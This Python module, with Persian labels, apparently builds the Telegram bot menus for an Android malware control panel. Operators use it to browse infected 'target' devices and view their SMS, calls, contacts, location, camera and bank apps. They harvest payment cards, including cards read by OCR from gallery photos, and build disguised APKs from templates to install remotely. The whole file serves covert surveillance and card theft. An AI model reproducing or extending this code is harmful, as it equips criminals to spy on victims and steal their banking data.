from telegram import InlineKeyboardButton, InlineKeyboardMarkup
from config import SERVER_URL


# ==================== Navigation Helpers ====================

def back_kb(callback="m:main"):
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🔙 بازگشت", callback_data=callback),
    ]])


def back_home_kb(back_cb="m:main"):
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🔙 بازگشت", callback_data=back_cb),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ]])


def nav_kb(refresh_cb, back_cb="m:main"):
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🔄 بروزرسانی", callback_data=refresh_cb),
        InlineKeyboardButton("🔙 بازگشت", callback_data=back_cb),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ]])


def confirm_kb(yes_cb, no_cb):
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("✅ بله", callback_data=yes_cb),
        InlineKeyboardButton("❌ نه", callback_data=no_cb),
    ]])


# ==================== Main Menu ====================

def main_menu_kb(targets_count=0, alerts_count=0):
    t_label = f"🎯 دستگاه‌ها ({targets_count})" if targets_count else "🎯 دستگاه‌ها"
    a_label = f"🔔 هشدارها ({alerts_count})" if alerts_count else "🔔 هشدارها"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(t_label, callback_data="m:targets"),
         InlineKeyboardButton("📊 آمار", callback_data="m:stats")],
        [InlineKeyboardButton("💰 موجودی", callback_data="m:balance"),
         InlineKeyboardButton("💳 کارت‌ها", callback_data="m:cards")],
        [InlineKeyboardButton("📩 SMS", callback_data="m:sms"),
         InlineKeyboardButton("📞 تماس‌ها", callback_data="m:calls")],
        [InlineKeyboardButton(a_label, callback_data="m:alerts"),
         InlineKeyboardButton("📍 موقعیت", callback_data="m:location")],
        [InlineKeyboardButton("🖼️ گالری", callback_data="m:gallery"),
         InlineKeyboardButton("📸 دوربین", callback_data="m:camera")],
        [InlineKeyboardButton("👥 مخاطب‌ها", callback_data="m:contacts"),
         InlineKeyboardButton("📦 اپ‌ها", callback_data="m:apps")],
        [InlineKeyboardButton("🏦 اپ بانکی", callback_data="m:bankapps"),
         InlineKeyboardButton("🔨 APK", callback_data="m:apk")],
        [InlineKeyboardButton("🛡️ امنیت", callback_data="m:sec"),
         InlineKeyboardButton("⚙️ تنظیمات", callback_data="m:settings")],
        [InlineKeyboardButton("❓ راهنما", callback_data="m:help")],
    ])


# ==================== Targets ====================

def targets_list_kb(targets):
    buttons = []
    for t in targets[:20]:
        emoji = "🟢" if t.get("status") == "online" else "🔴"
        name = (t.get("device_name") or "?")[:20]
        buttons.append([InlineKeyboardButton(
            f"{emoji} {name}",
            callback_data=f"t:view:{t['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("🔄 بروزرسانی", callback_data="m:targets"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def target_view_kb(tid):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("ℹ️ اطلاعات کامل", callback_data=f"t:info:{tid}"),
         InlineKeyboardButton("💰 موجودی", callback_data=f"t:balance:{tid}")],
        [InlineKeyboardButton("📩 SMS", callback_data=f"t:sms:{tid}"),
         InlineKeyboardButton("💳 کارت‌ها", callback_data=f"t:cards:{tid}")],
        [InlineKeyboardButton("🖼️ گالری", callback_data=f"t:gallery:{tid}"),
         InlineKeyboardButton("🏦 اپ بانکی", callback_data=f"t:bankapps:{tid}")],
        [InlineKeyboardButton("📸 اسکرین‌شات", callback_data=f"t:screenshot:{tid}"),
         InlineKeyboardButton("📍 موقعیت", callback_data=f"t:location:{tid}")],
        [InlineKeyboardButton("👥 مخاطب‌ها", callback_data=f"t:contacts:{tid}"),
         InlineKeyboardButton("📦 اپ‌ها", callback_data=f"t:apps:{tid}")],
        [InlineKeyboardButton("📞 تماس‌ها", callback_data=f"t:calls:{tid}"),
         InlineKeyboardButton("🔔 اعلان‌ها", callback_data=f"t:notifs:{tid}")],
        [InlineKeyboardButton("📲 نصب APK", callback_data=f"t:install:{tid}"),
         InlineKeyboardButton("🔄 Reboot", callback_data=f"t:reboot:{tid}")],
        [InlineKeyboardButton("📷 دوربین", callback_data=f"t:camera:{tid}"),
         InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:view:{tid}")],
        [InlineKeyboardButton("🔙 دستگاه‌ها", callback_data="m:targets"),
         InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


def target_picker_kb(section, targets):
    buttons = []
    for t in targets[:20]:
        emoji = "🟢" if t.get("status") == "online" else "🔴"
        name = (t.get("device_name") or "?")[:20]
        buttons.append([InlineKeyboardButton(
            f"{emoji} {name}",
            callback_data=f"p:{section}:{t['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("🔙 بازگشت", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


# ==================== Gallery ====================

def gallery_kb(photos, tid):
    buttons = []
    row = []
    for i, p in enumerate(photos[:12]):
        flag = "💳" if p.get("has_card_data") else "📷"
        fname = (p.get("file_name") or "?")[:10]
        row.append(InlineKeyboardButton(f"{flag} {fname}", callback_data=f"g:photo:{p['id']}"))
        if len(row) == 2:
            buttons.append(row)
            row = []
    if row:
        buttons.append(row)
    buttons.append([
        InlineKeyboardButton("💳 کارت‌دارها", callback_data=f"t:gallery_cards:{tid}"),
        InlineKeyboardButton("🌐 وب", url=f"{SERVER_URL}/gallery?target_id={tid}"),
    ])
    buttons.append([
        InlineKeyboardButton("📥 دریافت جدید", callback_data=f"t:fetchgallery:{tid}"),
        InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:gallery:{tid}"),
    ])
    buttons.append([
        InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def gallery_photo_kb(photo, tid):
    buttons = []
    if photo.get("has_card_data"):
        buttons.append([InlineKeyboardButton(
            "💳 کارت شناسایی شد", callback_data=f"t:cards:{tid}"
        )])
    buttons.append([
        InlineKeyboardButton("🔙 گالری", callback_data=f"t:gallery:{tid}"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def gallery_cards_kb(photos, tid):
    buttons = []
    row = []
    for p in photos[:12]:
        fname = (p.get("file_name") or "?")[:10]
        row.append(InlineKeyboardButton(f"💳 {fname}", callback_data=f"g:photo:{p['id']}"))
        if len(row) == 2:
            buttons.append(row)
            row = []
    if row:
        buttons.append(row)
    buttons.append([
        InlineKeyboardButton("🖼️ همه", callback_data=f"t:gallery:{tid}"),
        InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:gallery_cards:{tid}"),
    ])
    buttons.append([
        InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


# ==================== Cards ====================

def cards_list_kb(cards):
    if not cards:
        return InlineKeyboardMarkup([[
            InlineKeyboardButton("🔙 منو", callback_data="m:main"),
        ]])
    buttons = []
    for c in cards[:15]:
        num = c.get("card_number", "?")
        src = "🔍" if c.get("source") in ("ocr", "ocr_gallery") else "📱"
        tail = num[-4:] if len(num) >= 4 else num
        buttons.append([InlineKeyboardButton(
            f"{src} ••••{tail} — {c.get('bank_name', '?')[:20]}",
            callback_data=f"c:view:{c['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("🔄 بروزرسانی", callback_data="m:cards"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def cards_target_kb(cards, tid):
    if not cards:
        return back_home_kb(f"t:view:{tid}")
    buttons = []
    for c in cards[:15]:
        num = c.get("card_number", "?")
        src = "🔍" if c.get("source") in ("ocr", "ocr_gallery") else "📱"
        tail = num[-4:] if len(num) >= 4 else num
        buttons.append([InlineKeyboardButton(
            f"{src} ••••{tail} — {c.get('bank_name', '?')[:20]}",
            callback_data=f"c:view:{c['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("🔄 بروزرسانی", callback_data=f"t:cards:{tid}"),
        InlineKeyboardButton("🔙 بازگشت", callback_data=f"t:view:{tid}"),
    ])
    return InlineKeyboardMarkup(buttons)


def card_view_kb(card):
    tid = card.get("target_id", 0)
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 کارت‌ها", callback_data=f"t:cards:{tid}"),
         InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


# ==================== APK Menu ====================

def apk_menu_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📤 آپلود Template", callback_data="a:upload_help"),
         InlineKeyboardButton("📋 لیست Templateها", callback_data="a:tpl_list")],
        [InlineKeyboardButton("🔨 Build APK", callback_data="a:build_start"),
         InlineKeyboardButton("📦 APKهای ساخته‌شده", callback_data="a:built_list")],
        [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


def templates_list_kb(templates):
    buttons = []
    for t in templates[:10]:
        name = (t.get("name") or "?")[:30]
        buttons.append([InlineKeyboardButton(
            f"📋 {name}",
            callback_data=f"a:tpl_view:{t['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("📤 آپلود جدید", callback_data="a:upload_help"),
        InlineKeyboardButton("🔄 بروزرسانی", callback_data="a:tpl_list"),
    ])
    buttons.append([
        InlineKeyboardButton("🔙 APK", callback_data="a:menu"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def template_view_kb(tid):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔨 Build با این قالب", callback_data=f"a:build_tpl:{tid}")],
        [InlineKeyboardButton("🗑️ حذف", callback_data=f"x:yes:del_tpl:{tid}")],
        [InlineKeyboardButton("🔙 لیست", callback_data="a:tpl_list"),
         InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


def templates_build_kb(templates):
    buttons = []
    for t in templates[:8]:
        name = (t.get("name") or "?")[:30]
        buttons.append([InlineKeyboardButton(
            f"📋 {name}",
            callback_data=f"a:build_tpl:{t['id']}"
        )])
    buttons.append([InlineKeyboardButton("🔙 بازگشت", callback_data="a:menu")])
    return InlineKeyboardMarkup(buttons)


def built_apks_kb(apks):
    if not apks:
        return back_home_kb("a:menu")
    buttons = []
    for i, a in enumerate(apks[:10]):
        fn = (a.get("file_name") or a.get("filename") or "?")[:30]
        buttons.append([InlineKeyboardButton(
            f"📦 {fn}",
            callback_data=f"a:built_view:{i}"
        )])
    buttons.append([
        InlineKeyboardButton("🔄 بروزرسانی", callback_data="a:built_list"),
        InlineKeyboardButton("🔙 APK", callback_data="a:menu"),
    ])
    return InlineKeyboardMarkup(buttons)


def built_apk_view_kb(index, filename):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📲 نصب روی دستگاه", callback_data=f"a:install:{index}"),
         InlineKeyboardButton("⬇️ دانلود", callback_data=f"a:dl:{index}")],
        [InlineKeyboardButton("🗑️ حذف", callback_data=f"x:yes:del_apk:{filename}"),
         InlineKeyboardButton("🔙 لیست", callback_data="a:built_list")],
    ])


def install_target_kb(apk_index, targets):
    buttons = []
    for t in targets[:20]:
        emoji = "🟢" if t.get("status") == "online" else "🔴"
        name = (t.get("device_name") or "?")[:20]
        buttons.append([InlineKeyboardButton(
            f"{emoji} {name}",
            callback_data=f"a:do_install:{apk_index}:{t['id']}"
        )])
    buttons.append([
        InlineKeyboardButton("🔙 بازگشت", callback_data="a:built_list"),
    ])
    return InlineKeyboardMarkup(buttons)


# ==================== Build Flow ====================

def build_start_kb(templates):
    return templates_build_kb(templates)


def filename_step_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚡ خودکار", callback_data="b:auto_filename"),
         InlineKeyboardButton("🔙 بازگشت", callback_data="b:new_name")],
        [InlineKeyboardButton("❌ لغو", callback_data="b:cancel")],
    ])


def caption_step_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚡ خودکار", callback_data="b:auto_caption"),
         InlineKeyboardButton("🔙 بازگشت", callback_data="b:new_filename")],
        [InlineKeyboardButton("❌ لغو", callback_data="b:cancel")],
    ])


def caption_preview_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("✅ قبول", callback_data="b:caption_confirm"),
         InlineKeyboardButton("✏️ تغییر", callback_data="b:caption_edit")],
        [InlineKeyboardButton("⚡ خودکار", callback_data="b:auto_caption"),
         InlineKeyboardButton("❌ لغو", callback_data="b:cancel")],
    ])


def icon_step_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 بازگشت به caption", callback_data="b:new_caption"),
         InlineKeyboardButton("❌ لغو", callback_data="b:cancel")],
    ])


def build_result_kb(filename, target_id=None):
    buttons = []
    if target_id:
        buttons.append([InlineKeyboardButton(
            "📲 نصب روی دستگاه",
            callback_data=f"a:install:0"
        )])
    buttons.append([
        InlineKeyboardButton("🔨 ساخت مجدد", callback_data="a:build_start"),
        InlineKeyboardButton("🏠 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


def build_error_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 تلاش مجدد", callback_data="b:retry"),
         InlineKeyboardButton("🎨 تغییر اسم", callback_data="b:new_name")],
        [InlineKeyboardButton("🔙 منو", callback_data="m:main")],
    ])


def build_download_error_kb(filename):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔁 تلاش مجدد", callback_data=f"b:redownload:{filename}")],
        [InlineKeyboardButton("🌐 مرورگر", url=f"{SERVER_URL}/api/apk/download/{filename}")],
        [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


def build_send_error_kb(filename, size_mb):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔁 تلاش مجدد", callback_data=f"b:resend:{filename}")],
        [InlineKeyboardButton("🌐 دانلود", url=f"{SERVER_URL}/api/apk/download/{filename}")],
        [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


# ==================== Alerts ====================

def alerts_kb(alerts):
    buttons = []
    for a in alerts[:15]:
        aid = a.get("id")
        title = (a.get("title") or "?")[:25]
        icon = "🆕" if not a.get("sent") else "✅"
        buttons.append([InlineKeyboardButton(
            f"{icon} {title}",
            callback_data=f"al:view:{aid}"
        )])
    buttons.append([
        InlineKeyboardButton("✅ خوانده‌شده همه", callback_data="al:read_all"),
        InlineKeyboardButton("🔄 بروزرسانی", callback_data="m:alerts"),
    ])
    buttons.append([
        InlineKeyboardButton("🔙 منو", callback_data="m:main"),
    ])
    return InlineKeyboardMarkup(buttons)


# ==================== Security ====================

def security_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Reboot همه", callback_data="x:yes:rebootall"),
         InlineKeyboardButton("🔒 قفل همه", callback_data="x:yes:lockall")],
        [InlineKeyboardButton("📡 Broadcast", callback_data="sec:broadcast"),
         InlineKeyboardButton("🧹 پاک کردن Alerts", callback_data="x:yes:clearalerts")],
        [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


# ==================== Settings ====================

def settings_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🧹 پاک کردن Cache", callback_data="s:cache_clear"),
         InlineKeyboardButton("📊 وضعیت سرور", callback_data="m:stats")],
        [InlineKeyboardButton("ℹ️ نسخه", callback_data="s:version"),
         InlineKeyboardButton("🏠 منو", callback_data="m:main")],
    ])


# ==================== Backward compat (برای kدهای قدیمی) ====================

def main_menu():
    return main_menu_kb()


def targets_kb(targets):
    return targets_list_kb(targets)


def target_actions_kb(tid):
    return target_view_kb(tid)


def cards_kb(cards):
    return cards_list_kb(cards)


def back_kb_compat(callback="m:main"):
    return back_kb(callback)
